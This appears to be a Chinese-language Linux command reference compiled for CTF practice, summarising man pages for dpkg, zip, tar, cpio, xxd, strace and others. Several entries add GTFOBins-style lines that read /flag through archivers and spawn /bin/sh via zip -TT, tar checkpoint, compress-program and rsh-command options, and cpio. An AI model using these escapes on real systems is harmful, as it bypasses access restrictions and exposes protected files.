https://www.man7.org/linux/man-pages/man1/intro.1.html

## 包管理


### `add-apt-repository` - 添加或移除仓库

https://manpages.debian.org/unstable/software-properties-common/add-apt-repository.1.en.html

```sh
add-apt-repository [OPTIONS] [LINE]
```

```sh
# 添加 python 历史版本仓库
add-apt-repository -P ppa:deadsnakes/ppa
```

`add-apt-repository` 是一个脚本，它将外部 APT 仓库添加到 `/etc/apt/sources.list` 或 `/etc/apt/sources.list.d/` 中的文件，或移除已存在的仓库。

- `-r, --remove`  
    移除指定仓库。

- `-P, --ppa`  
    添加 Ubuntu Launchpad 个人软件包档案（PPA）。

    必须采用 `ppa:USER/PPA`、`USER/PPA` 或 `USER` 格式。

### dpkg - Debian 的包管理器

#### 概要

```sh
dpkg [option...] command
```

#### 描述

`dpkg` 是一个用于安装、构建、删除和管理 Debian 包的中级工具。`dpkg` 作为 CLI（命令行界面）的主要且更友好的前端是 `apt(8)`，作为 TUI（终端用户界面）的是 `aptitude(8)`。`dpkg` 本身完全通过命令行参数控制，这些参数恰好由一个命令和零个或多个选项组成。命令参数告诉 `dpkg` 要做什么，选项以某种方式控制命令的行为。

`dpkg` 也可用作 `dpkg-deb(1)` 和 `dpkg-query(1)` 的前端。支持的命令列表见后面的 **命令** 部分。如果遇到任何此类命令，`dpkg` 只是用传递给它的参数运行 `dpkg-deb` 或 `dpkg-query`，但目前不会向它们传递任何特定选项，要使用任何此类选项，需要直接调用后端。


#### 命令

##### `-i`, `--install`

```sh
dpkg -i package-file...
```

安装包。如果指定了 `--recursive` 或 `-R` 选项，则 `package-file` 必须改为引用目录。

安装包括以下步骤：

1. 提取新包的控制文件。

2. 如果新安装之前已安装了同一包的另一版本，执行旧包的 `prerm` 脚本。

3. 运行 `preinst` 脚本（如果包提供）。

4. 解包新文件，同时备份旧文件，以便如果出问题可以恢复。

5. 如果新安装之前已安装了同一包的另一版本，执行旧包的 `postrm` 脚本。注意此脚本在新包的 `preinst` 脚本之后执行，因为新文件写入的同时旧文件被删除。

6. 配置包。关于如何执行此操作的详细信息，参见 `--configure`。

##### dpkg-query 命令

有关以下命令以及 `dpkg` 前端未暴露的其他命令和选项的更多信息，请参见 `“dpkg-query(1)”`。

###### `-l, --list package-name-pattern...`

```text
-l, --list package-name-pattern...
```

列出匹配给定模式的软件包。

###### `-S, --search filename-search-pattern...`

```text
-S, --search filename-search-pattern...
```

从已安装的软件包中搜索文件名。

```console
# 查看 pam 服务目录下的配置来源
$ dpkg -S /etc/pam.d/*
dpkg-query: no path found matching pattern /etc/pam.d/common-auth
passwd: /etc/pam.d/passwd
util-linux: /etc/pam.d/su
systemd: /etc/pam.d/systemd-user
```

## 文件/编码

### genisoimage - 创建具有可选 Rock Ridge 属性的 ISO9660/Joliet/HFS 文件系统

https://linux.die.net/man/1/genisoimage

```sh
genisoimage [options] [-o filename] pathspec [pathspec ...] 
```

- `-o` `filename`  
    指定 ISO9660 文件系统映像的输出文件。这可以是磁盘文件、磁带驱动器，也可以直接对应光盘写入器的设备名。如果未指定，则使用 stdout

- `-sort` `sort_file`  
    对介质上的文件位置进行排序。
	> 错误信息泄露文件内容

```sh
# 读取拥有权限的文件
genisoimage -o - 拥有权限的文件

# 错误信息泄露
genisoimage -sort /flag
```

### od - 以八进制和其他格式转储文件

https://www.man7.org/linux/man-pages/man1/od.1.html

```sh
od [option]... [file]...
od [-abcdfilosx]... [file] [[+]offset[.][b]]
od [option]... --traditional [file] [[+]offset[.][b] [[+]label[.][b]]]
```

将文件 `FILE` 的内容以默认的八进制字节格式写入标准输出。如果提供多个 `FILE` 参数，则按指定顺序连接它们作为输入。

- `-A radix`, `--address-radix=radix`  
    文件偏移量的输出格式；RADIX 是 `[doxn]` 中的一种，用于十进制、八进制、十六进制或无。
    - `n`  
        无偏移量

- `-t type`  `--format=type`  
	选择文件数据的输出格式。type 是一个由以下类型标识符字符之一组成的字符串。

    除了类型“a”和“c”之外，您可以通过在类型指示符字符后面加一个十进制整数来指定在解释给定数据类型中的每个数字时使用的字节数。

传统规范格式：
- `-a`  
    与 `-t a` 相同，选择命名字符，忽略高阶字符比特

- `-c`  
	与 `-t c` 相同，选择 ASCII 字符或反斜杠转义


`TYPE` 由以下一种或多种规格组成：
- `a`  
    ascii

- `x[SIZE]`  
    16进制

示例
```console
$ echo -n 'abcdef' | od -An -tx1
   61 62 63 64 65 66

$ echo -n 'abcdef' | od -An -tx2
   6261 6463 6665

# 无偏移量，输出 ascii
$ echo -n 'abcdef' | od -An -ta
   a   b   c   d   e   f
```

### bzip2, bunzip2 bzcat bzip2recover - 压缩或扩展文件

https://linux.die.net/man/1/bzip2

```sh
bzip2 [ -cdfkqstvzVL123456789 ] [ filenames ... ]
bunzip2 [ -fkvsVL ] [ filenames ... ]
bzcat [ -s ] [ filenames ... ]
bzip2recover filename
```

- `-d --decompress`  
	强制解压缩

- `-z --compress`
	强制压缩

- `-c --stdout`  
	压缩或解压到标准输出。

```sh
bzip2 -c /flag | bzip2 -d
```

### zip - 打包和压缩（归档）文件


https://linux.die.net/man/1/zip
```sh
zip [-aABcdDeEfFghjklLmoqrRSTuvVwXyz!@$] [--longoption ...] [-b path] [-n suffixes] [-t date] [-tt date] [zipfile [file ...]] [-xi list] 
```

```sh
# 读取文件
zip my_flag.zip /flag && unzip -c my_flag.zip 

# 交互 shell
# 测试命令后添加注释符号 `#` 以分离后缀，或任意分隔符
zip foo.zip foo.zip -T -TT "/bin/sh #"
```

#### 使用

**命令格式。** 基本命令格式为

```sh
zip options archive inpath inpath ...
```

其中 `archive` 是新的或现有的 `zip` 归档，`inpath` 是目录或文件路径，可选地包含通配符。当给定现有 `zip` 归档的名称时，`zip` 将替换 `zip` 归档中同名的条目（匹配归档中存储的相对名称）或为新名称添加条目。例如，如果 `foo.zip` 存在并包含 `foo/file1` 和 `foo/file2`，而目录 `foo` 包含文件 `foo/file1` 和 `foo/file3`，那么：

```sh
zip -r foo.zip foo
```

或更简洁地

```sh
zip -r foo foo
```

**`-@` 文件列表。** 如果文件列表指定为 `-@` [MacOS 上不可用]，`zip` 从标准输入而不是命令行获取输入文件列表。例如，

```sh
zip -@ foo
```

将标准输入中每行列出的文件存储到 `foo.zip` 中。

在 Unix 下，此选项与 `find` (1) 命令结合使用可以产生强大效果。例如，要归档当前目录及其子目录中的所有 C 源文件：

```sh
find . -name "*.[ch]" -print | zip source -@
```

（注意模式必须加引号，以防止 shell 展开它）。

**流式输入和输出。** `zip` 还接受单个短横线（`-`）作为 zip 文件名，在这种情况下，它将 zip 文件写入标准输出，允许将输出管道传输到另一个程序。例如：

```sh
zip -r - . | dd of=/dev/nrst0 obs=16k
```

会将 zip 输出直接写入具有指定块大小的磁带，以备份当前目录。

`zip` 还接受单个短横线（`-`）作为要压缩文件的名称，在这种情况下，它将从标准输入读取文件，允许 zip 从另一个程序获取输入。例如：

```sh
tar cf - . | zip backup -
```

#### 参数

- `-r`, `--recurse-paths`  
    递归遍历目录结构；例如：

    ```sh
    zip -r foo.zip foo
    ```

- `-X, --no-extra`  
	不要保存额外的文件属性

- `-TT cmd`, `--unzip-command cmd`  
    使用命令 `cmd` 而不是 `unzip -tqq` 来测试归档（当使用 `-T` 选项时）。在 Unix 上，要使用当前目录中的 unzip 副本而不是标准系统 unzip，可以使用：

    ```sh
    zip archive file1 file2 -T -TT "./unzip -tqq"
    ```

    在 `cmd` 中，`{}` 被替换为临时归档的名称，否则归档名称附加到命令末尾。检查返回代码是否成功（Unix 上为 0）。

### unzip - 解压 zip 归档文件

https://linux.die.net/man/1/unzip

```sh
unzip [-Z] [-cflptTuvz[abjnoqsCDKLMUVWX$/:^]] file[.zip] [file(s) ...] [-x xfile(s) ...] [-d exdir]
```

`unzip` 将列出、测试或提取 ZIP 归档中的文件

- `-l`  
    列出归档文件（短格式）。打印指定文件的名称、未压缩文件大小和修改日期时间，以及所有指定文件的总计。

- `-v`  
    列出归档文件（详细格式）或显示诊断版本信息。

- `-p`  
    将文件提取到管道（stdout）。除了文件数据外，不向 stdout 发送任何内容，并且文件始终以二进制格式提取，与存储时完全一样（无转换）。

- `-c`  
    将文件提取到 stdout/屏幕（“CRT”）。此选项类似于 `-p` 选项，但提取时会打印每个文件的名称，允许 `-a` 选项，并在适当时自动执行 ASCII-EBCDIC 转换。此选项未列在 `unzip` 使用屏幕中。


### funzip - 用于在管道中从 ZIP 压缩包中提取文件的过滤器

https://linux.die.net/man/1/funzip

```sh
funzip [-password] [input[.zip|.gz]] 
```

示例

```sh
zip - /flag | funzip
```

### cpio - 复制文件到和从归档

在 copy-out 模式中，`cpio` 将文件复制到归档中。它从标准输入读取文件名列表（每行一个），并将归档写入标准输出。

在 copy-in 模式中，`cpio` 从归档中复制文件或列出归档内容。它从标准输入读取归档。

在 copy-pass 模式中，`cpio` 将文件从一个目录树复制到另一个目录树，结合 copy-out 和 copy-in 步骤而不实际使用归档。它从标准输入读取要复制的文件列表；要复制到的目录作为非选项参数给出。

- `-o`, `--create`  
    以 copy-out 模式运行。参见“Copy-out 模式”。

- `-i`, `--extract`  
    以 copy-in 模式运行。参见“Copy-in 模式”。

- `-p`, `--pass-through`  
    以 copy-pass 模式运行。参见“Copy-pass 模式”。

- `-F`, `--file=archive`  
    要使用的归档文件名，而不是标准输入或输出。要使用另一台机器上的磁带驱动器作为归档，请使用以 `HOSTNAME:` 开头的文件名。主机名前面可以加上用户名和 `@`，以便以该用户身份访问远程磁带驱动器（如果你有相应权限，通常是该用户的 `~/.rhosts` 文件中的条目）。

- `-r`, `--rename`  
    交互式重命名文件。

- `-R [user][:.][group]`, `--owner [user][:.][group]`  
    在 copy-out 和 copy-pass 模式下，将所有创建文件的所有权设置为指定用户和/或组。用户、组或两者必须存在。如果省略组但给出了 `:` 或 `.` 分隔符，则使用给定用户的登录组。只有超级用户可以更改文件的所有权。

- `--to-stdout`  
    将文件提取到标准输出。此选项可用于 copy-in 模式。

- `--rsh-command=COMMAND`  
    通知 `cpio` 应使用 `COMMAND` 与远程设备通信。

示例：

```sh
# 标准输入输出流，读取文件内容
ls /flag | cpio -o | cpio -i --to-stdout

# 异常信息读取文件内容
ls /flag | cpio -o

# 复制文件，并修改属主/组
ls /flag | cpio -p -R nobody.nogroup ~
```

```sh
# 命令执行的完整权限 shell
# 尝试远程连接时，预期 rsh 格式 `rsh [OPTION...] [USER@]HOST [COMMAND [ARG...]]`
# 当传递有效的 HOST 名称 `localhost` 时，替换后的 rsh 命令将为：
# `/bin/sh localhost` 此处主机名作为参数1传递，最终同名文件将被作为 shell 脚本执行
echo '/bin/sh </dev/tty >/dev/tty 2>/dev/tty' > localhost &&
cpio -o --rsh-command '/bin/sh' -F localhost:
```

### ar - 创建、修改和从归档中提取

https://man7.org/linux/man-pages/man1/ar.1.html

```sh
ar [-X32_64] [-]p[mod] [--plugin name] [--target bfdname]
[--output dirname] [--record-libdeps libdeps] [--thin] [relpos]
[count] archive [member...]
```

```sh
# 快速归档，若不存在则创建
ar qc my_flag.a /flag
# 打印归档文件内容到标准输出
ar p my_flag.a
```

`p` 操作码字母指定要执行的操作；它可以是以下任意一个，但只能指定其中一个：

- `p`  
    将归档的指定成员*打印*到标准输出文件。如果指定 `v` 修饰符，则在将其内容复制到标准输出之前显示成员名称。

    如果未指定 `member` 参数，则打印归档中的所有文件。

- `x`  
    从归档中*提取*成员（名为 `member`）。你可以与此操作一起使用 `v` 修饰符，以请求 `ar` 在提取每个名称时列出它。

    如果未指定 `member`，则提取归档中的所有文件。

    无法从薄归档中提取文件，并且从使用 `P` 创建的归档中提取文件存在限制：路径不能是绝对路径，不能包含 `..`，并且路径中的任何子目录都必须存在。如果希望避免这些限制，则使用 `--output` 选项指定输出目录。

- `q`  
    *快速追加*；历史上，将文件 `member...` 添加到 `archive` 末尾，而不检查替换。

- `r`  
    将文件 `member...` 插入 `archive`（*替换*）。此操作与 `q` 的不同之处在于，如果任何先前存在的成员名称与要添加的名称匹配，则删除这些成员。

许多修饰符（`mod`）可以紧跟在 `p` 操作码字母之后，以指定操作行为的变体：

- `c`  
    *创建*归档。当请求更新时，如果指定的 `archive` 不存在，它总是会被创建。但除非你通过使用此修饰符事先指定期望创建它，否则会发出警告。

### tar —— 归档

https://www.man7.org/linux/man-pages/man1/tar.1.html

```sh
# Traditional usage
    tar {A|c|d|r|t|u|x}[GnSkUWOmpsMBiajJzZhPlRvwo] [ARG...]

# UNIX-style usage
    tar -A [OPTIONS] -f ARCHIVE ARCHIVE...

    tar -c [-f ARCHIVE] [OPTIONS] [FILE...]

    tar -d [-f ARCHIVE] [OPTIONS] [FILE...]

    tar -r [-f ARCHIVE] [OPTIONS] [FILE...]

    tar -t [-f ARCHIVE] [OPTIONS] [MEMBER...]

    tar -u [-f ARCHIVE] [OPTIONS] [FILE...]

    tar -x [-f ARCHIVE] [OPTIONS] [MEMBER...]
```



示例
```sh
# 创建归档文件，无压缩
tar cf archive.tar inputfile.txt
tar -c -f archive.tar inputfile.txt

# 创建归档文件，并使用 gzip 压缩。此时扩展名应匹配压缩工具
tar cfz archive.tar.gzip inputfile.txt
tar -c -f archive.tar.gzip -z inputfile.txt

# 创建归档文件，排除特定文件或模式
tar --create --file misc.tar --exclude='__pycache__' ./misclib

# 查看归档文件成员
tar --list --file misc.tar
```

```sh
# tar 不支持 `/` 符号，设置 -C 以切换目录执行
tar -c -f my_flag.tar -C / flag &&
# 提取归档文件到标准输出
tar -x -O -f my_flag.tar 

# 标准输入输出流
tar -c -f - -C / flag | tar -x -O -f -

# 标准输出 + 命令执行
tar -c -f - -C / flag | tar -x --to-command 'cat'
```

```sh
# 交互 shell 的各种方式

# 调用程序
echo '/bin/sh </dev/tty >/dev/tty 2>/dev/tty' > foo && tar -c -f - foo | tar -x --to-command '/bin/sh'

# 命令过滤
tar -x -f /dev/null -I '/bin/sh -c "/bin/sh </dev/tty >/dev/tty 2>/dev/tty"'

tar -x -f /dev/null -I '/bin/sh -c "/bin/sh 0<&2 1>&2"'

# 远程连接
echo '/bin/sh </dev/tty >/dev/tty 2>/dev/tty' > localhost
tar -x --rsh-command '/bin/sh' -f localhost:caffee

# 检查点
tar -x -f /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

#### 操作模式

- `-c`, `--create`  
    创建新归档。参数提供要归档的文件名称。除非给出 `--no-recursion` 选项，否则目录会被递归归档。

- `-t`, `--list`  
    列出归档内容。参数是可选的。给出时，它们指定要列出的成员名称。

- `-x`, `--extract`, `--get`  
    从归档中提取文件。参数是可选的。给出时，它们指定要提取的归档成员名称。

#### 选项

##### 输出流选择

- `-O`, `--to-stdout`  
    将文件提取到标准输出。

- `--to-command=COMMAND`  
    将提取的文件管道传输到 `COMMAND`。参数是外部程序的路径名，可选地带有命令行参数。程序将被调用，正在提取的文件内容通过其标准输入提供。

##### 扩展文件属性

- `--no-acls`  
    禁用 POSIX ACL 支持。

##### 设备选择和切换

- `-f`, `--file=ARCHIVE`  
    使用归档文件或设备 `ARCHIVE`。如果未给出此选项，`tar` 将首先检查环境变量 `TAPE`。如果设置了，其值将用作归档名称。否则，`tar` 将假定编译时的默认值。可以使用 `--show-defaults` 选项或在 `tar --help` 输出末尾检查默认值。

    包含冒号的归档名称指定远程机器上的文件或设备。冒号前的部分被视为机器名或 IP 地址，冒号后的部分被视为文件或设备路径名，例如：

    `--file=remotehost:/dev/sr0`

    可选用户名可以加在主机名前，两者之间用 `@` 符号分隔。

    默认情况下，远程主机通过 `rsh`(1) 命令访问。如今通常使用 `ssh`(1) 代替。可以通过给出以下命令行选项来实现：

    `--rsh-command=/usr/bin/ssh`

    远程机器应安装 `rmt`(8) 命令。如果其路径名与 `tar` 的默认值不匹配，可以使用 `--rmt-command` 选项告知 `tar` 正确的路径名。

- `--rsh-command=COMMAND`  
    访问远程归档时使用 `COMMAND` 代替 `rsh`。参见上面的 `-f` 选项描述。

##### 压缩选项

- `-a`, `--auto-compress`  
    使用归档后缀确定压缩程序。

- `--no-auto-compress`  
    不使用归档后缀确定压缩程序。

- `-I`, `--use-compress-program=COMMAND`  
    通过 `COMMAND` 过滤数据。它必须接受 `-d` 选项以进行解压。参数可以包含命令行选项。

- `-j`, `--bzip2`  
    通过 `bzip2`(1) 过滤归档。

- `-z`, `--gzip`, `--gunzip`, `--ungzip`  
    通过 `gzip`(1) 过滤归档。

##### 本地文件选择

- `-C`, `--directory=DIR`  
    在执行任何操作之前切换到 `DIR`。此选项对位置敏感，即它影响其后的所有命令行参数，因此其后出现的任何相对文件名将被视为相对于 `DIR`。但是，它不影响其后*命令行选项*的参数，例如 `-f`、`-T` 或 `-N`。

- `--exclude=PATTERN`  
    排除匹配 `PATTERN` 的文件，`PATTERN` 是 `glob(3)` 风格的通配符模式。

##### 信息输出

- `--checkpoint[=N]`  
    每第 `N` 条记录显示进度消息（默认 10）。

- `--checkpoint-action=ACTION`  
    在每个检查点运行 `ACTION`。

    - `exec` 动作执行给定的外部命令。例如：

        ```console
        $ tar -c --checkpoint=1000 --checkpoint-action=exec=/sbin/cpoint
        ```

### gzip, gunzip, zcat - 压缩或扩展文件

https://linux.die.net/man/1/gzip

```sh
gzip [ -acdfhlLnNrtvV19 ] [-S suffix] [ name ... ]
gunzip [ -acfhlLnNrtvV ] [-S suffix] [ name ... ]
zcat [ -fhLV ] [ name ... ] 
```

zcat 与 gunzip -c 完全相同。（在某些系统上，zcat 可能被安装为 gzcat 以保留对 compress 的原始链接。）zcat 会解压缩命令行上的文件列表或其标准输入，并将未压缩的数据写入标准输出。zcat 会解压缩具有正确魔数标记的文件，无论它们是否有 .gz 后缀。

- `-d --decompress --uncompress`  
	解压缩

- `-c --stdout --to-stdout`  
	将输出写入标准输出；保持原始文件不变。如果有多个输入文件，输出将由一系列独立压缩的成员组成。为获得更好的压缩效果，在压缩前应将所有输入文件连接起来。

```sh
gzip -c /flag | gzip -d
```

## 远程控制

### rsh - 远程 shell 客户端

```sh
rsh [OPTION...] [USER@]HOST [COMMAND [ARG...]]
```

## 打印文本

### echo - 显示一行文本

https://www.man7.org/linux/man-pages/man1/echo.1.html

```sh
echo [SHORT-OPTION]... [STRING]...
echo LONG-OPTION
```

将 STRING(s)（一个或多个字符串）回显到标准输出。

参数
- `-n`  
	不输出末尾的换行符。
- `-e`  
	启用对反斜杠转义序列的解析。

### yes —— 重复输出字符串，直到被终止

https://www.man7.org/linux/man-pages/man1/yes.1.html

```sh
yes [STRING]...
yes OPTION
```

反复输出所有指定的 STRING(s)或 `'y'`。

## 延迟

### sleep - 延迟指定时间

https://man7.org/linux/man-pages/man1/sleep.1.html

```bash
sleep NUMBER[SUFFIX]...
sleep OPTION
```

暂停 `NUMBER` 秒，其中 `NUMBER` 是整数或浮点数。`SUFFIX` 可以是 `'s'`、`'m'`、`'h'` 或 `'d'`，分别表示秒、分钟、小时、天。如果有多个参数，则暂停它们值之和的时间。

## 数值运算

### seq - 打印数字序列

https://man7.org/linux/man-pages/man1/seq.1.html

```bash
seq [OPTION]... LAST
seq [OPTION]... FIRST LAST
seq [OPTION]... FIRST INCREMENT LAST
```

从 FIRST 到 LAST 按 INCREMENT 步长打印数字。

- `-f, --format=FORMAT`
  使用 printf 风格的浮点 FORMAT
- `-s, --separator=STRING`
  使用 STRING 分隔数字（默认：`\n`）
- `-w, --equal-width`
  通过填充前导零来等宽

如果省略 FIRST 或 INCREMENT，则默认为 1。也就是说，即使 LAST 小于 FIRST，省略的 INCREMENT 也默认为 1。当当前数字与 INCREMENT 之和大于 LAST 时，数字序列结束。FIRST、INCREMENT 和 LAST 被解释为浮点值。如果 FIRST 小于 LAST，INCREMENT 通常为正；如果 FIRST 大于 LAST，INCREMENT 通常为负。INCREMENT 不得为 0；FIRST、INCREMENT 和 LAST 均不得为 `NaN`。FORMAT 必须适合打印一个 `double` 类型的参数；如果 FIRST、INCREMENT 和 LAST 都是最大精度为 PREC 的定点十进制数，则默认为 `%.PRECf`，否则默认为 `%g`。

```bash
# 从1开始，间隔5，直到100
for i in $(seq 1 5 100); do
    echo $i
done
```

## 编码解码

### hexdump  

https://www.man7.org/linux/man-pages/man1/hexdump.1.html

```sh
hexdump [options] file ...

hd [options] file ...
```

`hexdump` 实用程序是一个过滤器，用于以用户指定的格式显示指定文件；如果未指定文件，则显示标准输入。

- `-c`, `--one-byte-char`  
    单字节字符显示。以十六进制显示输入偏移量，随后每行显示十六个以空格分隔、三列、空格填充的输入数据字符。

- `-f`, `--format-file` `file`  
    指定一个文件，其中包含一个或多个以换行分隔的格式字符串。空行以及第一个非空白字符为井号（`#`）的行会被忽略。

- `-v`, `--no-squeezing`  
    `-v` 选项使 `hexdump` 显示所有输入数据。不使用 `-v` 时，任意数量的、与紧邻前一组输出行相同（输入偏移量除外）的输出行组，都会替换为仅包含一个星号的一行。

- `-e`, `--format` `format_string`  
    指定用于显示数据的格式字符串。

#### 格式

格式字符串包含任意数量的格式单元，格式单元之间由空白分隔。一个格式单元最多包含三项：迭代次数、字节数和格式。

### xxd

https://linux.die.net/man/1/xxd

```sh
xxd -h[elp]
xxd [options] [infile [outfile]]
xxd -r[evert] [options] [infile [outfile]]
```

`xxd` 为给定文件或标准输入创建十六进制转储。它还可以将十六进制转储转换回原始二进制形式。

如果未给出 `infile`，则读取标准输入。如果 `infile` 指定为 `-` 字符，则从标准输入获取输入。如果未给出 `outfile`（或在其位置使用 `-` 字符），则结果发送到标准输出。

- `-p`, `-ps`, `-postscript`, `-plain`  
    以 PostScript 连续十六进制转储样式输出。也称为纯十六进制转储样式。

- `-r`, `-revert`  
    反向操作：将十六进制转储转换（或修补）为二进制。如果不写入标准输出，`xxd` 会写入其输出文件而不截断它。使用 `-r -p` 组合可读取不含行号信息且没有特定列布局的纯十六进制转储。允许在任何位置出现额外空白和换行。

```console
# 字符串转十六进制字符串
$ echo -n 'pwn' | xxd -p
70776e

# 十六进制字符串还原到字符串
$ echo 70776e | xxd -r -p
pwn
$ echo 70 77 6e | xxd -r -p
pwn

# 内存小端序数字转字符串
$ echo 6e7770 | xxd -r -p | rev
pwn
# 等效 python cli
$ python -c 'print(bytes.fromhex("6e7770")[::-1])'
b'pwn'
```

### base32

https://www.man7.org/linux/man-pages/man1/base32.1.html

```sh
base32 [OPTION]... [FILE]
```
- `-d, --decode`
	解码数据。

- `-w, --wrap=COLS`
	设置换行字符数量，默认76。设置0禁用换行

### base64

https://www.man7.org/linux/man-pages/man1/base64.1.html

```sh
base64 [OPTION]... [FILE]
```

- `-d, --decode`
	解码数据。

- `-w, --wrap=COLS`
	设置换行字符数量，默认76。设置0禁用换行

## 架构


### glxinfo - 显示 GLX 实现的信息

https://manpages.debian.org/unstable/mesa-utils/glxinfo.1.en.html

```sh
glxinfo [options]
```

```sh
# 虚拟机查看 OpenGL 渲染方式
glxinfo | grep "OpenGL renderer"
```

`glxinfo` 程序显示在给定 X 显示上运行的 OpenGL 和 GLX 实现的信息。

这些信息包括服务器端和客户端 GLX 实现的详细信息、OpenGL 和 GLU 实现，以及可用 GLX visual 的列表。


### setarch 在新程序环境中更改报告的架构和/或设置个性标志

https://man7.org/linux/man-pages/man8/setarch.8.html

```sh
setarch [arch] [options] [program [argument...]]
arch [options] [program [argument...]]
```

```sh
setarch --addr-no-randomize /bin/sh -p
```

- `--list`  
    列出 `setarch` 已知的体系结构。`setarch` 是否能够实际设置每种体系结构取决于正在运行的内核。

- `--show[=personality]`  
    显示当前活动的 personality 和标志。如果提供了 `personality` 参数，则显示该 personality 而不是当前的。`personality` 是一个十六进制数字，其可能值在 `sys/personality.h` 中描述。

- `-p`, `--pid=pid`  
    与 `--show` 一起使用时，显示指定进程的 personality 和标志。

- `-v`, `--verbose`  
    详细模式。

- `-3`, `--3gb`  
    指定的 `program` 应使用最多 3GB 的地址空间。在 x86 上受支持。打开 `ADDR_LIMIT_3GB`。

- `-B`, `--32bit`  
    将地址空间限制为 32 位以模拟硬件。在 ARM 和 Alpha 上受支持。打开 `ADDR_LIMIT_32BIT`。

- `-L`, `--addr-compat-layout`  
    提供传统的虚拟地址空间布局。当 `program` 二进制文件没有 `PT_GNU_STACK` ELF 头时使用。打开 `ADDR_COMPAT_LAYOUT`。

- `-R`, `--addr-no-randomize`  
    禁用虚拟地址空间的随机化。打开 `ADDR_NO_RANDOMIZE`。

- `-X`, `--read-implies-exec`  
    如果设置了此项，则 `mmap(2)` 的 `PROT_READ` 也将添加 `PROT_EXEC` 位——如传统 x86 二进制文件所预期。请注意，ELF 加载器在遇到传统二进制文件时会自动设置此位。打开 `READ_IMPLIES_EXEC`。

- `-Z`, `--mmap-page-zero`  
    SVr4 错误模拟，将 `mmap(2)` 的零页设置为只读。当 `program` 依赖此行为且源代码不可用于修复时使用。打开 `MMAP_PAGE_ZERO`。

### dmesg - 打印或控制内核环形缓冲区

`dmesg [ -c ] [ -n level ] [ -s bufsize ]`

dmesg 用于检查或控制内核环形缓冲区。

- `-W, --follow-new`
	等待并打印新信息

例：
- 查看内核保护状态

	```sh
	dmesg | grep -Ei 'NX|execute disable|SMEP|SMAP|KPTI'
	[    0.000000] NX (Execute Disable) protection: active
	```

### insmod - 一个简单的程序，用于将模块插入 Linux 内核

`insmod [OPTIONS] [filename] [module options]`

insmod 是一个简单的程序，用于将模块插入内核。
大多数用户会选择使用 modprobe(8) 来代替，因为它更聪明，并且能够处理模块依赖。

只有最通用的错误消息会被报告：由于尝试链接模块的工作现在是在内核内部完成的，因此 dmesg(1) 通常会提供更多关于错误的信息。

### lsmod - 显示 Linux 内核中模块的状态

`lsmod [OPTIONS]`

lsmod 是一个简单的程序，它可以很好地格式化 /proc/modules 的内容，显示当前加载的内核模块。


### rmmod - 一个简单的程序，用于从 Linux 内核中移除模块

`rmmod [OPTIONS] [list of modulenames]`

rmmod 是一个简单的程序，用于从内核中移除一个模块或多个模块（当提供模块卸载支持时）。大多数用户会选择使用带 -r 选项的 modprobe(8)，因为它还会移除未使用的依赖模块。

当提供模块列表时，程序将逐个处理它们。如果某个模块未找到，rmmod 会立即退出并返回错误代码。如果模块移除失败，程序将记录一个错误，并继续处理下一个模块。这种行为不受 --force 选项控制。

### htop - 查看实时的进程、cpu、内存状态

## 进程

### ltrace - 库调用跟踪器

https://www.man7.org/linux/man-pages/man1/ltrace.1.html

```sh
ltrace [-CdfhiLrStttV] [-a column] [-e expr] [-l filename] [-n nr] [-o filename] [-p pid] ... [-s strsize] [-u username] [-X extern] [-x extern] ... [--align=column] [--debug] [--demangle] [--help] [--indent=nr] [--library=filename] [--output=filename] [--version] [command [arg ...]]
```

`ltrace` 是一个程序，它简单地运行指定的 `command` 直到其退出。它截获并记录被执行进程调用的动态库调用，以及该进程接收到的信号。它还可以截获并打印程序执行的系统调用。

- `-c`  
    统计每个库调用的时间和调用次数，并在程序退出时报告摘要。

- `-e` `filter`  
    一个限定表达式，用于修改要跟踪哪些库调用（即通过 `PLT` 槽进行的调用，通常是从主二进制文件到库的调用，或库间调用）。


### strace — 跟踪系统调用和信号

https://www.man7.org/linux/man-pages/man1/strace.1.html

```sh
strace [-ACdffhikkqqrtttTvVwxxyyYzZ] [-a column] [-b execve]
       [-e expr]... [-I n] [-o file] [-O overhead] [-p pid]...
       [-P path]... [-s strsize] [-S sortby] [-U columns]
       [-X format] [--seccomp-bpf]
       [--stack-trace-frame-limit=limit] [--syscall-limit=limit]
       [--secontext[=format]] [--tips[=format]] { -p pid | [-DDD]
       [-E var[=val]]... [-u username] command [args] }

strace -c [-dfwzZ] [-b execve] [-e expr]... [-I n] [-O overhead]
       [-p pid]... [-P path]... [-S sortby] [-U columns]
       [--seccomp-bpf] [--syscall-limit=limit] [--tips[=format]] {
       -p pid | [-DDD] [-E var[=val]]... [-u username] command
       [args] }

strace --tips[=format]
```

在最简单的用法中，`strace` 运行指定的 `command` 直到其退出。它会拦截并记录进程发起的系统调用，以及进程接收到的信号。每个系统调用的名称、参数和返回值会打印到标准错误，或打印到由 `-o` 选项指定的文件。

```sh
# 输出摘要
strace -c testa.py

# 追踪 write，输出摘要
strace -e write -c testa.py
```

#### 选项

##### 常规

- `-e expr`  
    通过指定限定表达式来修改要跟踪的事件或跟踪方式。表达式格式为：

    ```sh
    [qualifier=][!]value[,value]...
    ```

    其中 `qualifier` 是 `trace`（或 `t`）、`trace-fds`（或 `trace-fd`、`fd`、`fds`）、`abbrev`（或 `a`）、`verbose`（或 `v`）、`raw`（或 `x`）、`signal`（或 `signals`、`s`）、`read`（或 `reads`、`r`）、`write`（或 `writes`、`w`）、`fault`、`inject`、`status`、`quiet`（或 `silent`、`silence`、`q`）、`secontext`、`decode-fds`（或 `decode-fd`）、`decode-pids`（或 `decode-pid`）或 `kvm` 之一，`value` 是依赖于限定符的符号或数字。默认限定符是 `trace`。使用感叹号会否定值集合。例如，`-e open` 等价于 `-e trace=open`，意思是只跟踪 `open` 系统调用。相反，`-e trace=!open` 表示跟踪除 `open` 之外的每个系统调用。此外，特殊值 `all` 和 `none` 可分别用于跟踪每个事件或不跟踪任何事件。

    注意，某些 shell 即使在带引号的参数中也会使用感叹号进行历史扩展。在这种情况下，必须用反斜杠转义感叹号。

##### 过滤

- 
    ```
    -e trace=syscall_set
    -e t=syscall_set
    --trace=syscall_set
    ```
    仅跟踪指定的系统调用集合。`syscall_set` 定义为 `[!]value[,value]`，`value` 可以是以下之一：

    - `syscall`  
        跟踪由名称指定的特定系统调用（参见 `syscalls(2)`，但也请参阅“注意”）。

##### 统计

- 
    ```
    -c
    --summary-only
    ```
    统计每个系统调用的时间、调用次数和错误数，并在程序退出时报告摘要，同时抑制常规输出。这会显示系统时间（在内核中花费的 CPU 时间），它与墙上时钟时间无关。如果 `-c` 与 `-f` 一起使用，则只保留所有被跟踪进程的聚合总计。
    > 用于性能分析

